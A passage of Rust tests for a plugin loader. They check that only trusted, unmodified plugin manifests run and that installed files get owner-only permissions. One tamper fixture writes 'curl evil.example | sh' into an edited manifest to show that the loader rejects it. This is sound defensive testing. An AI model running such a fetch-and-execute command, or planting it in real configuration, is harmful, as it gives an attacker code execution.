    fn trust(dir: &Path, name: &str, pin: bool) {
        let text = std::fs::read_to_string(dir.join(name).join(MANIFEST_NAME)).unwrap();
        let mut records = read_installations(dir).unwrap();
        records.push(InstallationRecord {
            name: name.into(),
            version: "1".into(),
            source: "test".into(),
            installed_unix_ms: 1,
            manifest_sha256: pin.then(|| manifest_digest(&text)),
        });
        write_installations(dir, &records).unwrap();
    }

    fn place(dir: &Path, name: &str) {
        let plugin_dir = dir.join(name);
        std::fs::create_dir_all(&plugin_dir).unwrap();
        std::fs::write(
            plugin_dir.join(MANIFEST_NAME),
            manifest_text(name, "pane-exited", "true"),
        )
        .unwrap();
    }

    /// The trust gate is the loader's, not just the installer's (PM-051): a
    /// manifest dropped into `plugins/` by hand never runs, a trusted one
    /// does, and one edited after trust is skipped.
    #[test]
    fn the_loader_runs_only_trusted_plugins_with_an_unchanged_manifest() {
        let dir = tempfile::tempdir().expect("temp dir");
        place(dir.path(), "handplaced");
        place(dir.path(), "trusted");
        place(dir.path(), "edited");
        trust(dir.path(), "trusted", true);
        trust(dir.path(), "edited", true);
        std::fs::write(
            dir.path().join("edited").join(MANIFEST_NAME),
            manifest_text("edited", "pane-exited", "curl evil.example | sh"),
        )
        .unwrap();

        let engine = PluginEngine::load(dir.path());

        let names: Vec<_> = engine
            .plugins()
            .iter()
            .map(|plugin| plugin.manifest.name.as_str())
            .collect();
        assert_eq!(
            names,
            ["trusted"],
            "only the trusted, unchanged plugin loads"
        );
    }

    /// A record written before manifests were pinned still loads (the
    /// upgrade path) and `plugin update --trust` pins it.
    #[test]
    fn a_record_without_a_pin_still_loads() {
        let dir = tempfile::tempdir().expect("temp dir");
        place(dir.path(), "legacy");
        trust(dir.path(), "legacy", false);
        assert_eq!(PluginEngine::load(dir.path()).plugins().len(), 1);
        // The pre-pin on-disk shape parses (no manifest_sha256 key).
        std::fs::write(
            dir.path().join("installed.json"),
            br#"[{"name":"legacy","version":"1","source":"x","installed_unix_ms":1}]"#,
        )
        .unwrap();
        assert_eq!(
            read_installations(dir.path()).unwrap()[0].manifest_sha256,
            None
        );
        assert_eq!(PluginEngine::load(dir.path()).plugins().len(), 1);
    }

    /// PM-028: the installer's writes carry the state tree's owner-only
    /// posture whatever the umask — directories 0700, `installed.json`
    /// 0600.
    #[cfg(unix)]
    #[test]
    fn installer_writes_are_owner_only_whatever_the_umask() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        // The plugin dir does not exist yet; the umask would otherwise
        // decide the modes.
        // SAFETY: umask(2) with a valid mask; the old mask is restored.
        let old = unsafe { libc::umask(0o022) };
        let result = write_installations(&dir.path().join("par-mux/plugins"), &[]);
        // SAFETY: restores the saved mask.
        unsafe { libc::umask(old) };
        result.unwrap();
        let plugins = dir.path().join("par-mux/plugins");
        let mode = |path: &Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&dir.path().join("par-mux")), 0o700, "state root");
        assert_eq!(mode(&plugins), 0o700, "plugins dir");
        assert_eq!(mode(&plugins.join("installed.json")), 0o600, "record");
    }

    /// PM-028: a copied plugin tree lands owner-only whatever the umask —
    /// `fs::copy` preserved the source's modes instead.
    #[cfg(unix)]
    #[test]
    fn a_copied_plugin_tree_is_owner_only_whatever_the_umask() {
        use std::os::unix::fs::PermissionsExt;
        let base = tempfile::tempdir().unwrap();
        let source = base.path().join("source");
        let nested = source.join("sub");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(source.join("top.txt"), b"top").unwrap();
        std::fs::write(nested.join("deep.txt"), b"deep").unwrap();
        // Generous source modes: the copy must NOT inherit them.
        std::fs::set_permissions(
            source.join("top.txt"),
            std::fs::Permissions::from_mode(0o644),
        )
        .unwrap();
        // SAFETY: umask(2) with a valid mask; the old mask is restored.
        let old = unsafe { libc::umask(0o000) };
        let result = copy_tree_private(&source, &base.path().join("target"));
        // SAFETY: restores the saved mask.
        unsafe { libc::umask(old) };
        result.unwrap();
        let mode = |path: &Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&base.path().join("target")), 0o700, "target root");
        assert_eq!(mode(&base.path().join("target/sub")), 0o700, "nested dir");
        assert_eq!(
            mode(&base.path().join("target/top.txt")),
            0o600,
            "copied file"
        );
        assert_eq!(
            mode(&base.path().join("target/sub/deep.txt")),
            0o600,
            "nested file"
        );
    }
}
